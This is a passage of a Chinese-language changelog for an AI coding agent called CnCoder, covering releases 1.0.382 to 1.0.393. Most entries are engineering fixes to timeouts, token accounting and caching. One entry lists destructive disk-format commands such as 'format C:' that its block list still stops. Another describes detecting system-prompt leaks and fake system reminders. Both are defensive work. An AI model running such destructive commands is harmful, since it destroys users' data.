  - **根因 6（子代理扁平参数不容错）**：模型 3 次把 `agent_type`/`description`/`prompt` 放在顶层（漏包 tasks 数组）全部 InvalidArguments，第 4 次才成功。新增扁平参数自动包装为单元素 `tasks` 数组（agent.rs 与 executor.rs fallback 双路径同构实现），缺参错误文案改为完整正确格式示例。
  - **根因 7（摘要信封标记不统一）**：规则压缩注入 `[已压缩历史摘要]`、LLM 压缩注入 `[会话摘要]`，而摘要器只过滤前者，旧信封被反复当对话内容再总结。现两条路径统一为 `[已压缩历史摘要]`，过滤器同时兼容历史残留的 `[会话摘要]`/`[压缩的对话摘要]`。
  - **确定性天花板兜底**：新增 `enforce_context_ceiling`（零 LLM 调用 5 级递进：工具结果 3000→1000→300 字符、剥自产摘要块、其余消息 1500 字、从最旧整组丢弃配对消息、终极 300 字兜底），压缩完成后若水位仍高于阈值 60% 立即强制裁到达标线；闸门跳过时同样以它兜底；丢弃消息时全序列修复孤立 tool 结果（防 API 400，含并行 tool 结果连号场景）。早期工具结果省略文案不再诱导模型立即重读工具（实测 registry.rs 被反复重读 6 次）。
- **工程质量**：新增回归测试覆盖天花板达标、任务目标/末尾保护、孤立 tool 全序列降级、摘要字符封顶（顺带修复截断边界混用字节偏移与字符索引导致 CJK 文本截完仍超长 610 字的 bug）、自产摘要块剥离（闭合/未闭合）、压缩常量护栏、扁平参数包装三态；`cargo test --workspace` 全绿，`cargo clippy --workspace --all-targets` 零警告，前端 `tsc --noEmit` 通过。

## [CLI/GUI 1.0.393] - 2026-09-26

### Summary of changes

- **修复子代理 fan-out 超时链事故：同轮 4 次串行派发拖垮工具阶段后，已完成子代理结果全部丢弃、活跃槽位永久泄漏，任务零产出烂尾**（会话事件取证 `session_202609260004029070000.json`：模型把一个全面检查任务拆成 4 次 `run_subagents_parallel`、每次仅 1 个 explore 子代理串行调用，第 4 批把整个工具阶段拖过 1200s 外层兜底，前 3 批已完成结果随 future 被 drop 全部归零；随后 3 次路由推理 120s 超时、600s 无正文切模型，最终会话 Error 收尾——零修复、零计划）。取证定位 6 个相互叠加的根因并逐一修复：
  - **根因 1（超时预算倒挂）**：单个子代理 worker 总超时 900s，而父会话工具阶段外层墙钟仅 1200s，模型拆成多批串行调用必然撑爆。新增**批次级墙钟 `SUBAGENT_BATCH_WALL_SECS=600s`**（编译期断言 `×2 ≤ 1200` 守住预算护栏）：每批最多 600s 必须返回，配合同轮只允许一次 fan-out 调用，单轮工具阶段子代理最多占用 600s。
  - **根因 2（超时丢弃全部已完成结果）**：批级墙钟到点时不再整体丢弃 future——abort 未完成 worker 后，**已完成 worker 的结果原样保留并随本次返回**，未完成任务合成明确的失败结果（提示缩小范围后重派），父代理至少能利用部分产出而非从零自查。
  - **根因 3（active_agents 槽位永久泄漏）**：JoinSet drop/abort worker task 时任务取消既非 panic（`catch_unwind` 捕获不到）也不执行后续注销语句，Running 僵尸条目残留，可用槽位逐次减少直至后续派发全部报"已达到最大并行子代理数限制 (4)"。新增 `ActiveAgentGuard` RAII 守卫：注册即占位、Drop 必移除（同步 `try_write` 快路径 + 锁竞争时后台异步回收 + 批次末尾僵尸清理三层兜底），正常返回/报错/panic/task abort 四条路径都保证槽位回收。
  - **根因 4（工具耗时埋点恒为假 0）**：`process_tool_calls` 在执行**结束后**才 `Instant::now()` 取耗时，`ToolCallFinished.duration_ms` 与 trajectory 统计全部恒为 0ms（会话日志里子代理 0ms、read_file 全 0/1ms 即此因，不代表工具瞬间完成）。现计时移到每个工具执行前后（并行/串行两条路径分别计时），事件与轨迹统计均为真实墙钟。
  - **根因 5（worker 无 idle/工具独立超时）**：流式收集 `stream.next()` 裸 await，网关半死（连接不断但不吐 chunk）时只能烧满 worker 总超时。新增 **chunk-idle 超时 180s**（持续吐 chunk 的长推理不受影响，静默断流 180s 即提前失败）；inline worker 单个工具执行新增 **300s 独立墙钟**，超时只判该工具失败、worker 继续下一轮，不杀整个子代理。
  - **根因 6（同轮重复 fan-out 不拦截）**：`process_tool_calls` 新增同轮 fan-out 拆单守卫——同一轮只放行第一个 `run_subagents_parallel`/`task` 调用，其余直接返回明确引导（必须合并进一次 `run_subagents_parallel` 的 tasks 数组、最多 4 个并行），零并行收益的串行多批派发从源头消失。
  - **外层中止事件配对**：工具阶段被 1200s 兜底/用户停止强制中止后，为「已发 ToolCallStarted 但永远等不到 Finished」的调用补发 `ToolCallFinished(success=false)`，前端工具卡片不再永久转圈；下一轮 `repair_unpaired_tool_calls` 继续补占位 tool_result 保证 API 不报 400。
  - **结果排序修正**：并行子代理结果此前按 JoinSet 完成顺序 push，父代理汇总文案的「任务 #1/#2…」与实际任务错位；现按提交索引归位，编号与 tasks 数组一一对应。
- **工程质量**：新增 6 个回归测试（task abort/panic/正常完成三路径槽位回收、并行结果按提交顺序归位、同轮 fan-out 拦截 + 占位文案与索引不错位、事件配对），超时常量预算以编译期断言固化；`cargo test --workspace` 全绿（cncoder-core 2001 项等全套件零失败），`cargo clippy --workspace --all-targets` 零警告，前端 `tsc --noEmit` 通过。

## [CLI/GUI 1.0.392] - 2026-09-25

### Summary of changes

- **修复任务总结「📊 本轮对话：输入 X / 输出 Y」系统性少算的问题**（用户质疑 token 统计准确性后的专项核查结论：主干口径正确，但存在 4 类确定性漏算，实测当日用量账本中多轮对话 prompt/completion 整轮为 0）。
  - **统一账单口径**：新增 `Usage::billable_input_tokens(provider)`。Anthropic 协议下 `input_tokens` 与 `cache_read_input_tokens`/`cache_creation_input_tokens` 是**并列三块**（此前三处累加点都只加了第一块，缓存命中越多的会话少算越严重）；OpenAI/DeepSeek/通义/智谱等协议下 `prompt_tokens` **已包含**缓存命中，直接使用不得翻倍。主推理三处累加点（`run_single`、`step_decide` 的 Continue/Final 分支）统一走新记账方法 `account_inference_usage`，前端逐轮事件透出的 `prompt_tokens` 与最终 SessionStats 同口径，逐轮累加与总结覆盖值不再打架。
  - **子代理 token 回流**：子代理（task / run_subagents_parallel）独立子进程/内联循环跑出来的全部 token 此前**完全不计入**父会话总结。`SubagentResult` 新增 `input_tokens_used`/`output_tokens_used`（`#[serde(default)]`，旧 worker JSON 完全兼容，`tokens_used` 保留为两者之和）；inline/fork 两条执行链按账单口径分别累计并透传，父 agent 收到结果后累加进任务统计（fork 路径对旧版 worker 的仅有总数无拆分字段做了不漏总量的兼容处理）。
  - **流式无 usage 轮次估算兜底**：内置 provider 默认不发 `stream_options.include_usage`（规避国内聚合网关误导性 400），部分网关流式末块因此不回 usage，整轮 token 直接归零。现对 OpenAI 兼容协议增加**官方端点 host 白名单**（api.openai.com / api.deepseek.com / SiliconFlow / OpenRouter / Together / Fireworks / Groq / Mistral / xAI / DashScope compatible-mode / 智谱 / 火山方舟 / Moonshot 等）默认开启 include_usage 拿精确用量，既有「400 自动移除参数并重试、此后永久降级」机制对白名单同样生效；聚合网关维持不发，收不到 usage 时按「输入=上下文静态估算+工具 schema、输出=本轮产出字符/4」**只补任务统计、不写权威账本**，并打 warn 日志标明估算来源。
  - **辅助模型调用计入**：LLM 上下文压缩（compaction）、/recap 会话回顾、Goal Gate Judge 评审、后台 turn-digest 摘要此前 usage 全部丢弃。任务内调用经 `account_aux_usage` 同时进任务统计与用量账本；脱离 AgentLoop 的后台 digest/独立压缩流程经 `record_aux_usage`（source=`aux:<kind>`）至少进全局账本，仪表盘今日/本月统计不再漏掉这些真实计费请求。`compact_with_llm` 签名改为回传 `(bool, Option<Usage>)`。
- **估费修复**：`estimate_cost_with_cache` 增加 provider 参数——Anthropic 缓存读按 10%、缓存写按 125% 计价；OpenAI 系缓存命中已含在 prompt 全价中，此前又对 cache 字段加价 10% 构成重复计费，现该部分一律为 0。顺带修正定价表单元测试长期失效的问题：旧断言是无 `abs` 的单边比较（`cost - 期望值 < 0.001`），费用小 1000 倍时也恒为真，改为绝对误差断言。
- **测试账本隔离**：`cargo test` 中未显式将 `CNCODER_HOME` 指向临时目录的 mock 调用（prompt=10/completion=20）此前写入真实 `~/.cncoder/usage` 账本污染仪表盘（实测当日 40 条记录中 28 条是测试 mock）。`append_record` 增加测试守卫：仅用量核算自测（已设临时 CNCODER_HOME）允许落盘，生产构建不受影响。
- **工程质量**：新增回归测试覆盖账单口径（Anthropic 三块相加/OpenAI 不翻倍）、缓存计价 provider 差异、估算兜底 state 累加、`SubagentResult` 新旧 JSON 兼容；`ProviderType` 相关调用点消除歧义 Clone。`cargo test --workspace` 全绿（cncoder-core 1996 项、cncoder-models 235 项等全套件零失败），`cargo clippy --workspace --all-targets` 零警告，前端 `tsc --noEmit` 通过。

## [CLI/GUI 1.0.391] - 2026-09-25

### Summary of changes

- **MCP 服务器支持「启用/停用」开关：停用的服务器平时不连接、工具不进入提示词，需要时一键临时启用**（用户需求：Playwright MCP 约 24 个 `browser_*` 工具此前只要 GUI 开着就每轮对话常驻工具清单，与浏览器无关的任务也白付 token 并干扰工具选择）。
  - `McpServerConfig` 新增 `auto_connect` 布尔字段（`#[serde(default=true)]`，旧 `mcp_servers.json` 缺该字段一律视为启用，**完全向后兼容**，现有 Tavily 等服务器行为不变）。
  - GUI 启动加载持久化 MCP 时跳过 `auto_connect=false` 的服务器：不拉起 npx/子进程、不注册工具 → 不进 ToolRegistry、不进模型工具清单。
  - 新增 Tauri 命令 `set_mcp_enabled(name, enabled)` 并已注册到 invoke 白名单：**启用**=立即拉起子进程（30s 超时）、list_tools 验证通过后实时注册工具并推送共享客户端，下一条消息即可调用，无需重启；启动/握手失败则返回错误且不翻转标志，不会写入"标记启用却永远连不上"的配置。**停用**=实时停止客户端、注销工具（下一轮起工具清单消失），**配置保留不删**。
  - 设置 → MCP 面板每个持久化服务器新增「停用/启用」按钮（带处理中态与悬停说明）与「已停用」徽标；服务器列表改为以持久化配置为准构建——停用态（无实时连接、不出现在状态接口里）仍然显示，停用后不会从面板消失。
  - CLI 同步尊重项目级 `.mcp.json` / `.cncoder/mcp.json` 中的 `auto_connect: false`（缺省 true）。
- **`.playwright-mcp/` 加入 `.gitignore`**：该目录是 Playwright MCP 运行时自动落盘的页面快照 yml（工作产物，非源码），此前以 untracked 状态残留在工作区。
- **工程质量**：新增 `test_mcp_server_config_auto_connect_defaults_true` 回归测试（旧 JSON 缺字段→true、显式 false→false）；`cargo test --workspace` 全绿（cncoder-tools 762 项、cncoder-core 1993 项等全套件零失败），`cargo clippy --workspace --all-targets` 零警告，前端 `tsc --noEmit` 通过。

## [CLI/GUI 1.0.390] - 2026-09-25

### Summary of changes

- **系统提示词逐行精简（模型可见文本累计减少约 2.3k 字符，核心硬规则一条不少）**。参照 pi coding agent「一句话 preamble + 短句规则」的风格，对三层提示词及子代理提示做逐行逐字压缩，只删重复解释与事故叙述性文字：
  - **Tier1 静态主提示词** `DEFAULT_SYSTEM_PROMPT`：1620 字符（-428，约 -21%）。六条工作原则合并同类表述（保留"先定位根因再动手""规划前先探索""最小变更""改完必验证+产物冒烟""安全确认""如实汇报"全部硬规则）；工具段去掉与 `<tool_usage_guidelines>` 重复的工具名罗列和与环境块重复的 shell 细则，保留"只能用清单内工具名""绝对路径/old_str 逐字一致""只读并行/写串行"；子代理段删掉模型无需知道的运行参数（80% 预算、100 轮上限、检查点数量）；节约 token 段合并重复的"先查上下文"表述。"你是 CnCoder，专业 AI 编码助手"开头原样保留（v1.0.388 prompt_echo 指纹检测依赖该字样）。
  - **Tier2 半动态环境块**：224 字符（-109）。删除与工具指南重复的"文件操作优先用专用工具"整行，路径沙箱规则压缩为一句；PowerShell/POSIX 语法提示去掉与主提示词重复的"多行脚本写临时文件"。
  - **Tier3 动态段**：当前模型块 -15；桌面打包门控块 559 字符（-179），五条规则保留全部事故教训（index.html 实际位置、app.isPackaged、重新打包、实际启动产物、asar list），去掉【】小标题与重复展开；停止前提醒 -48；空回复续写用 `TASK_SUMMARY_INSTRUCTION` 372 字符（-279，约 -43%），六个总结分区与 `<summary-start>`/`## 任务完成`/`</summary-end>` 格式契约完整保留。
  - **模式提示词**（构建/计划/组合/审查/调试）：1016 字符（-475，约 -32%）。构建模式删除与主提示词重复的"先读文件/并行/确认/总结"四条；其余四段去口水话，工作流与分级标准不丢。
  - **子代理提示词** `build_system_prompt`：2011 字符（-591，约 -23%）。Explore/Plan/General 三类保留全部预算纪律（聚焦检查点、边查边记录防预算耗尽、大文件定位后精读、宁窄而深），删除"你的任务是…"等客套；fork 通知 -约30 字符；只读/受限写权限提示各压缩一半。
  - **run_command 工具描述**：103 字符（-55），删除与主提示词/环境块双重重复的 pwsh 与临时文件规则，保留"仅用于外部程序、文件操作用专用工具、以环境信息为准"。
- **缓存稳定性不变**：所有改动文本仍严格归位原层级（静态段无逐轮变量、打包门控仍在 Tier3 末条 user），仅一次性改变静态哈希，不破坏三层前缀缓存分层。
- **工程质量**：`cargo test --workspace` 全绿（cncoder-core lib 1993 项等全套件零失败），`cargo clippy --workspace --all-targets` 零警告（顺带修复 4 处测试代码 `&vec!`、1 处单参数 `concat!`、1 处常量断言、1 处文档列表缩进的既有告警），前端 `tsc --noEmit` 通过。

## [CLI/GUI 1.0.389] - 2026-09-25

### Summary of changes

- **修复新会话纯问答被"示例任务"污染、并在答完之后长时间空转的问题**（用户反馈：8:03 新开会话切换模型后问"你现在用的模型名是啥？"，模型答完模型名又开始长时间"思考"，还输出了完全不相干的内容——`config 相关文件：src/config.ini`、`包含 TODO 的代码行：src/config.ini:12 → TODO: 补充超时处理`）。经会话事件取证（`session_202609250803195800001.json`：1287 条事件中 1247 条是重复的 "lock"/"locklock" 垃圾思考增量），确认三个独立根因并逐一修复：
- **根因 1（无关内容）——few-shot 教学示例缺少"这是虚构示例"的框架，被模型当成真实请求继续作答**。`build_few_shot_messages()` 的工具调用示例（含"找到项目里所有 config 相关文件和包含 TODO 的代码行"及其假 `tool_result`）以真实 user/assistant/tool 形态**无条件**注入，而"仅作格式参考"的说明**只在上下文压缩后才注入**——新会话（`compaction_count=0`）完全没有框架，弱模型遂照着示例继续作答，输出的 config/TODO 内容与示例假结果逐字吻合。修复：示例块首新增显式开场框架（声明内容全部为虚构演示、禁止执行/禁止回答示例问题/禁止复述示例内容、并说明"其后带 `<session-context>` 信封的才是真实对话"），每条示例 user 消息再加内联标记`【示例·虚构】`；框架只加在块首（不追加收尾消息，避免出现连续三条 user 消息被部分网关拒绝）。新增回归测试锁定框架与内联标记不被回退移除。
- **根因 2（答完还在"思考"）——auto_review 对任何最终回复都触发，纯问答也要跑三个维度、作用域为整个项目的只读审查子代理**。取证：该会话 5 次 `ReviewStarted`，模型在 00:09:26 答完后审查一直跑到 00:14:08（**4 分 42 秒**）才被用户中断；更早一次仅 17 token 的一行回答耗时 **190 秒**。修复：新增本轮"是否发生过成功写操作"标记 `task_mutation_observed`（`run()`/`run_single()` 每轮重置，`step_execute` 成功执行 `edit_file/write_file/delete_file/move_file` 时置位），auto_review 门槛收紧为「开关开启 && 有子代理管理器 && **本轮真的改过文件** && 回复非空」，纯问答不再空转。
- **根因 3（"思考很久"里的死等）——退化思考流没有任何检测，只能等 180 秒兜底**。模型思考流退化成重复垃圾（"lock"刷屏）时连接始终活跃，idle 超时、HTTP 超时都不触发，实测用户 90 秒即手动中断。修复：新增纯函数 `detect_degenerate_thinking` 与阈值常量（累计思考 ≥ 400 字符且出现过的不同字符 ≤ 6 种，或同一思考增量连续重复 ≥ 60 次），仅在本次推理**尚未产出任何正文**时判定，命中立即中断本次推理并向前端给出明确 Warning（"模型思考输出已退化为重复内容…请更换模型或简化任务后重试"），不再长时间空转。新增 3 个回归测试（复现 "lock" 刷屏事故 + 重复增量 + 正常中英文长思考不误判）。
- **工程质量**：`cargo test --workspace` 全绿（cncoder-core lib 1993 项、cncoder-tools lib 761 项及全部集成套件、cncoder-models 234 项等，零失败），`cargo clippy --workspace --all-targets` 零警告，前端 `tsc --noEmit` 通过。

## [CLI/GUI 1.0.388] - 2026-09-25

### Summary of changes

- **修复首轮（零工具调用、23 token）即吐出 `<system-reminder>你的自主循环即将耗尽, 任务完成后请说明结果</system-reminder>` 并终止的幻觉事故**。根因之一：轮次提醒在 `max_iterations=1` 且 `iteration=0` 的首轮也会注入，模型（尤其故障切换后的弱模型）把它当成系统指令直接复读收尾。现轮次提醒仅在自主循环模式（`max_iterations>1`）且非首轮（`iteration>0`）注入，首轮永远不再出现该文案。
- **新增"输出异常检测 + 自动恢复"防线**（`detect_output_anomaly`，最多自动恢复 2 次）：①**伪造系统提醒**（fake_reminder）——输出含 `<system-reminder` 等系统标记、剥除标记块后正文不足 30 个非空白字符，判定为复读系统文案而非真实作答，拦截后注入纠正提示重新推理；②**系统提示词回显**（prompt_echo）——输出命中"你是 CnCoder"指纹、`tool_usage_guidelines`/`<skills_metadata>`/`## CodeGraph`/`Session context` 等提示词独有标记之一且全文超过 600 字符，判定模型把系统提示词整段抄回（9/22 故障切换后弱模型回显 1.5 万字符旧提示词即属此类），同样拦截恢复，不再把内部提示词泄漏给用户。新增 6 个回归测试。
- **修复工具调用被 Schema/预过滤层拒绝导致的失败循环**：
  - **MCP 工具被模型私自加参即整调用失败**：模型给 Playwright 等 MCP 工具附加臆想参数（如 `intent`）时，服务端 schema 若声明 `additionalProperties:false` 会直接拒绝整个调用。现执行层在调用前自动剥离 schema 未声明的顶层字段（仅在显式禁止额外属性时生效，schema 宽松的服务器不受影响），调用正常进行。新增 4 个回归测试。
  - **废弃/别名工具名在 Agent 预过滤层被硬拒**：建立唯一权威别名表 `resolve_tool_name`（grep_search/search_content/find/search_in_file→search_files，apply_patch/multi_edit/insert_at_line→edit_file，create_file→write_file，copy_file/create_directory/run_python/run_javascript/git\_*→run_command，web_fetch→web_search，search_session_history→read_session_history，及大小写/分隔符变体），入口处直接重写到现存工具并真实执行，模型无需自我纠正一轮；未收录的纯臆造名仍返回"工具不存在 + 相似工具建议 + 不要臆造"硬反馈，纠错建议表同步补齐 task→run_subagents_parallel、web_fetch→web_search 等确定性映射。
- **彻底清除已删除的 CodeGraph 残留指令**：Agent/子代理提示词、上下文剪枝保护名单、工具意图日志/上下文选择器注释、`crates/config.toml` 中的 codegraph 配置行全部清理——模型看到的提示词与 13 个真实注册工具严格一致，不再出现"按 CodeGraph 章节操作"这类指向已删功能的指令（GUI 内部非模型可见的符号索引命名保留）。
- **修复 ask_user 暂停-恢复机制在工具表收窄后整体失效**：ask_user、list_available_tools、list_mcp_servers 是 AgentLoop/执行器直接处理的元工具（不在 ToolRegistry），但决策层 InvalidTool 过滤只豁免了 task，注册表收窄后 ask_user 在决策阶段被判"工具不存在"，暂停等待用户输入的分支永远走不到（此即 CHANGELOG v1.0.387/v1.0.384 记载的历史遗留失败 `test_run_ask_user_pause_and_resume` 的真实根因，本次修复并转为常驻回归）。
- **顺带修复两个被陈旧测试暴露的真实 bug**：①`move_file` 注册 schema 的权威参数名是 `target`，处理器却只认 `destination/dst`，模型按 schema 传参必然失败——现 `target`（首选）/`destination/dst/to` 均接受，`source` 侧补 `from` 别名；②`git_log` 的 git 英文报错友好转换原本只在执行器包装层对 `git_` 前缀工具名生效，直调路径拿到的是 raw git 输出，现转换下沉进处理器本身。
- **工程质量**：注册表与模型可见工具表面收敛为 13 个内置工具（read_file/write_file/edit_file/delete_file/search_files/list_directory/run_command/web_search/todo_write/run_subagents_parallel/list_sessions/read_session_history/move_file，MCP 工具动态注册），删除已无引用的 tool_suggestion 模块及子代理提示词中的 grep_search/codegraph 字样，所有面向模型的错误文案改用现存工具名；旧工具执行函数保留为不可达兼容层。全工作区测试零失败（cncoder-core 1988、cncoder-tools lib 761 及全部集成套件、cncoder-models 234 等），clippy `--workspace --all-targets` 零警告，前端 tsc 通过。

## [CLI/GUI 1.0.387] - 2026-09-25

### Summary of changes

- **修复任务执行过程中看不到最新流式输出、总要手动点「回到底部」的问题**。根因：①发送消息瞬间用户气泡/运行占位先撑高列表（此时运行状态尚未置位），等流式真正开始时 Virtuoso 已判定"不在底部"，而其 `followOutput` 只能在已贴底时维持跟随、无法从离底状态启动；②v1.0.366 的滚动修复把 `atBottomStateChange(false)` 一律当成"用户滚离底部"，但流式追加时内容高度持续增长、smooth 跟随动画短暂落后都会产生瞬时离底（SIZE_INCREASED），并非用户操作，跟随却被永久停止。本次修复：任务启动时无条件钉住底部；运行期间由 150ms 定时器主动贴底（不依赖 Virtuoso 内部状态），并在流式/回放期间把虚拟列表的预渲染缓冲放到极大（等价于全部消息挂载实测）——Virtuoso 对已卸载条目只能按默认高度估算，长会话里工具卡片的真实高度远超估算值，内部总高与真实高度持续偏差上千 px，是一切贴底定位都"停在距底部一大截"的根因，全量实测后定位即真实底部（流式结束自动恢复常规虚拟化并补落一次底部）；只在**用户真实滚动输入**（鼠标滚轮 / 触摸 / 键盘翻页 / 拖拽滚动条）之后短时间内发生的离底才暂停跟随并显示「回到底部」，程序跟随、高度重算造成的瞬时离底忽略，用户滚回底部即恢复跟随。同时移除 v1.0.374 的"离底 10 秒无操作强制拉回底部"（旧误判的兜底，会把正在翻看历史的用户突然拽走）。事件流回放同样沿用该跟随逻辑；并修复回放开始时 Virtuoso 因列表清空、条目稳定 ID 重新编号而复用旧测量缓存，导致回放只反复渲染同一条历史消息、流式思考与工具卡片不显示的问题（开始回放时整体重挂载虚拟列表）。
- **修复「思考折叠预览字符数」设置在任务执行过程中不生效**：此前该设置只在思考整轮结束后才折叠，流式期间实时思考无论多长都全量展开，长思考会把最新输出和任务过程挤出视口。现流式期间同样尊重该设置——超出 N 字时只显示**最新的 N 个字符**（尾部，即最新流出的内容），并标注"实时输出中，仅显示最新 N 字"；设为 0（不折叠）时保持完整实时展开。思考结束后的折叠行为不变（保留前 N 字 + 省略号，点击展开）。新增 3 个回归测试。

## [CLI/GUI 1.0.386] - 2026-09-25

### Summary of changes

- **修复 `Format-Table` 等 PowerShell 命令被误判为禁止的磁盘格式化命令**（用户反馈：run_command 里管道到 `Format-Table` 被判为极度危险命令）。根因有两层：①沙箱审批层的 token 边界匹配把连字符 `-` 当作词边界，于是单个 token `Format-Table` 被"边界前缀匹配"命中危险词 `format`；②执行层硬拦截用裸子串 `"format "` 匹配，还会误伤 `-Format <值>` 参数（如 `Get-Date -Format yyyy-MM-dd`）。修复：token 匹配把 `-` 视为标识符续接字符（PowerShell cmdlet 统一是"动词-名词"形式），只有空白分隔的独立词 `format` 才命中；执行层改为精确检测"独立命令词 `format`/`format.com` + 紧跟空格 + 参数（盘符/开关）"，`Format-Table`/`Format-List`/`-Format`/`rustfmt` 全部放行，`format C:`、`format /q D:`、`cmd /c format e: /q` 等真实危险命令仍硬拦。两层各新增回归测试。
- **修复加载项目时右上角提示连续弹出三遍**：启动期同一项目有三路自动加载触发（800ms 兜底查询、1.5s 事件、2.5s 重发事件），且每次都会重跑 `set_config` 反复重置会话。现用 ref 做幂等去重，同一项目只真正加载并提示一次；加载失败时才放行让后续兜底重试。

## [CLI/GUI 1.0.385] - 2026-09-25

### Summary of changes

- **致命修复：打开任何项目（选择文件夹 / 从历史项目打开）资源管理器都显示"空目录"**。根因是 GUI 后端 `set_config("project_root")` 在持有 `state.config` 的 **tokio 写锁期间**调用了 `reload_plugin_runtime`，而后者内部第一行又通过 `get_project_root` 去申请同一把锁的读锁——tokio `RwLock` 不可重入，同任务持写再读会**永久自锁**。连锁反应：①配置永远写不进去（config.toml 时间戳停在打开项目之前）；②前端随后调用的 `list_files` 需要同一把配置读锁，被无限阻塞，文件树一直是空；③窗口注册表/标题更新等后续逻辑全部走不到。前端"打开文件夹"对 `set_config` 还是 fire-and-forget，失败只进 console 不弹提示，所以表面只看到"空目录"。修复：`reload_plugin_runtime` 改为由调用方显式传入 `project_root`（死锁点直接传刚 canonicalize 的新根，其余 5 个插件启停/安装/卸载调用点先取根再传入，均不持配置锁）；前端打开文件夹与命令行 `--project-root` 自动加载两条路径都改为**先 await 配置落盘、再切换文件树根路径**，失败弹 toast 而不是静默。
- 该自锁自 v1.0.369（项目切换后重建 PluginRuntime 的逻辑引入）起潜伏：应用启动自动恢复上次项目不走 `set_config`，所以日常无感；一旦切换到别的项目就必现。本次经 CDP 连接已安装的 v1.0.384 实机复现（切换项目的 `set_config` 调用永久挂起），修复后同路径验证秒级返回且文件列表正常。

## [CLI/GUI 1.0.384] - 2026-09-25

### Summary of changes

- **修复任务完成通知弹出前闪现一个黑色 CLI 窗口**（用户反馈：通知总是先闪一下 PowerShell 黑窗再出现 Toast）。根因：`show_system_notification` 通过 `powershell.exe` 调 WinRT Toast 时未设置 `CREATE_NO_WINDOW` 创建标志。已加 `creation_flags(0x08000000)` 并附加 `-WindowStyle Hidden`，与项目内其他子进程调用的统一惯例一致，通知不再产生任何可见窗口。
- **修复「思考折叠预览字符数」设置不生效**：根因不是后端字段（链路完好），而是 `ChatPanel.tsx` 中 `MessageItem = memo(...)` 的自定义比较器漏比 `reasoningPreviewLen`——拖动滑块后设置值虽更新，已渲染的消息项被 memo 拦截、新预览长度传不到 `ReasoningBlocks`。比较器补上该字段后实时生效；顺手修正设置滑块 onChange 传字符串导致本地配置字段类型与 `AppConfig`（数字）不一致的问题。
- **再修两个影响 Prompt Cache 命中率的隐患**：
  - **持久记忆/代码检索注入位置错误**：旧实现把检索到的相关记忆作为独立 `system` 消息注入。首轮它位于用户消息之前，会被 `step_build_prompt` 的头部 system 清理逻辑直接删除（模型根本看不到）；多轮对话中它残留在历史中部，发送层又会把【所有】system 消息提升进各 provider 的系统字段——每轮检索结果随用户查询变化且位于 tools/历史之前，逐轮击穿 tools 与历史前缀缓存，Anthropic 路径还可能因每个 system 块都带 ephemeral 而超过 4 断点上限触发 400。现改为把检索内容以 `<retrieved_context>` 前缀块折叠进当轮 user 消息（语义上它本就是本轮输入的 RAG 上下文），一旦形成即字节固定，处于可滚动命中的历史缓存区。
  - **历史中部的运行时 system 提示污染稳定系统前缀**：策略提示/中断通知等运行时 system 此前会被 Anthropic/Gemini 发送层无差别提升进 system 字段并打上缓存断点。现三条链路统一为：只提升【开头连续】的 Tier1/Tier2/Tier3 系统消息；Anthropic 把历史中部 system 原位降级为 user 文本块（空文本丢弃，连续 user 角色合法，断点数永不超 4）；Gemini 折叠进相邻 user turn 的 parts（保持 user/model 交替，system_instruction 前缀保持字节稳定）；OpenAI 系中部 system 在线缆上合法且形成后字节稳定，维持原样。另外「桌面应用打包规则」按近 12 条消息关键词门控、会在会话中途出现/消失，已从 Tier2（半动态）移到 Tier3（动态，重定位到末条 user），门控翻转不再击穿 Tier2/tools/历史三层缓存。
- **工程质量**：清理 CodeGraph 移除后遗留的死代码（5 个不可达工具执行函数、2 个残留桩函数、tree-sitter 全家桶 workspace 声明与 profile 优化项）；clippy 工作区零警告（含文档格式、冗余闭包等历史告警一并修复）；消除前端打包的 5 条 vite 动态/静态重复导入告警（Editor 中对已被 Layout 静态引入的面板去掉无效 lazy）与 chunk 体积告警（阈值按最大按需产物 monaco worker 调整）。唯一保留的构建提示是 Tauri 标识符 `com.cncoder.app` 的 macOS 专属咨询——该标识符在 Windows 上派生 NSIS 产品码与 `%APPDATA%` 数据目录，修改会导致已安装用户无法原地升级且配置/会话丢失，且项目不发布 macOS，故不动。
- 测试：cncoder-models 234 全绿（新增 4 个中部 system 处理回归测试）；cncoder-core 1990 通过（唯一失败为改动前即存在的 `test_run_ask_user_pause_and_resume`，已对照干净基线确认无关）；cncoder-tools 709 通过（42 失败与干净基线完全一致，均为环境依赖的既有失败）；前端 tsc 与 ReasoningBlocks 回归测试通过。

## [CLI/GUI 1.0.383] - 2026-09-24

### Summary of changes

- **提升输入缓存（Prompt Cache）命中率**：修复一个 v1.0.382 之前就存在的缓存漏洞——Tier3 动态系统后缀（自主循环轮次提醒、并行派发提醒，迭代号每轮变化）作为 system 消息位于稳定系统前缀之后、tools 数组之前，前缀缓存从首 token 起逐字节匹配，这段每轮变化的文本会让其后的 **tools 缓存与全部对话历史缓存逐轮失效**。
  - 动态系统段打 `cncoder_dynamic` 标记，在 provider 发送层移出系统前缀、重定位到当轮最后一条 user 消息（该消息每轮本来就是新内容，不污染任何稳定前缀；动态段仅存在于每轮临时构建的发送消息，不写入会话历史）。Anthropic chat/stream 双路径、OpenAI 兼容系（DeepSeek/Qwen 等自动前缀缓存）、Gemini（隐式上下文缓存）三条发送链路全部覆盖；普通文本输入与自主循环续跑（末条为 tool_result）两种形态均兼容。
  - **Anthropic 新增第 4 个缓存断点**：利用 4 断点上限（原用 3 个：Tier1 尾/Tier2 尾/最后一个工具），在倒数第二条消息（最后一条是当轮新输入，不缓存）标记 ephemeral，覆盖 few-shot + 会话信封 + 对话历史，断点随对话推进逐轮滚动命中。
  - 效果：system 稳定段 → tools → 对话历史前缀全程字节稳定，多轮对话的缓存命中范围从"仅系统前缀"扩大到"几乎全部输入"；v1.0.382 的提示词/schema 缩短经审计不破坏缓存（内容仍逐轮确定、位置不变），缩短反而提高固定段占比。
- **验证「思考折叠预览字符数」设置仍然有效**：设置项（0=不折叠，默认 150，最大 1000）→ 前端 `ReasoningBlocks` 的完整链路经审计与测试确认完好（0 时永不折叠；>0 时思考结束且超长自动折叠为前 N 字符预览、点击可展开；流式进行中不折叠）。新增 5 个前端回归测试锁定该行为。
- 测试：cncoder-models 231 个用例全绿（新增 7 个动态段重定位/缓存断点测试）；cncoder-core 1987 通过（唯一失败为改动前即存在的 flaky 用例，已对照基线确认无关）；前端 21 个测试文件 300 个用例全绿，tsc 通过；全 workspace release 编译通过。

## [CLI/GUI 1.0.382] - 2026-09-24

### Summary of changes

- **首轮输入 token 再降约 42%**（用户实测"你是谁？"首轮输入 16,942 → 估算约 10,000 tokens；固定开销估算 15,117 → 8,679），不改变任何功能行为：
